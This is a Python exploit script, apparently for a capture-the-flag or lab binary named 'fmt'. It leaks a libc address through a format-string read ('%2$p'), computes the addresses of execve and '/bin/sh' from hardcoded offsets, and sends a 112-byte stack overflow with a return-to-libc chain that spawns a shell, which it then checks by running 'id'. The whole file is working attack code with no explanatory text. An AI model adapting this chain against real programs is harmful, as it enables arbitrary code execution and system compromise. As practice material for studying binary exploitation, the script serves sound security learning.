#!/usr/bin/env python3
import os, pty, subprocess, re, sys, time, select

STDIN_OFF=0x2365a0; EXECVE_OFF=0xea300; BINSH_OFF=0x1cb167
RET=0x804901f
ZERO=0x0804c01c   # .bss, zero dword -> empty argv array

def rd(fd,t=1.0):
    out=b''; end=time.time()+t
    while time.time()<end:
        r,_,_=select.select([fd],[],[],0.05)
        if r:
            try: d=os.read(fd,4096)
            except OSError: break
            if not d: break
            out+=d
    return out

def run():
    m,s=pty.openpty()
    p=subprocess.Popen(['./fmt'],stdin=s,stdout=s,stderr=s,close_fds=True)
    os.close(s)
    o=rd(m,0.4)
    os.write(m,b'%2$p\n'); o+=rd(m,0.4)
    nums=re.findall(rb'0x[0-9a-fA-F]+',o)
    leak=int(nums[0],16)
    base=leak-STDIN_OFF; execve=base+EXECVE_OFF; binsh=base+BINSH_OFF
    print('leak=%#x base=%#x execve=%#x binsh=%#x'%(leak,base,execve,binsh))
    pl=b'A'*112
    pl+=execve.to_bytes(4,'little')+RET.to_bytes(4,'little')
    pl+=binsh.to_bytes(4,'little')+ZERO.to_bytes(4,'little')+(0).to_bytes(4,'little')
    pl+=b'\n'
    os.write(m,pl); after=rd(m,0.8)
    os.write(m,b'id\n'); after+=rd(m,1.2)
    os.write(m,b'echo M12345\n'); after+=rd(m,1.2)
    st=p.poll()
    print('poll=%s'%st)
    print('AFTER=%r'%after)
    try:p.kill()
    except:pass
    os.close(m)

run()
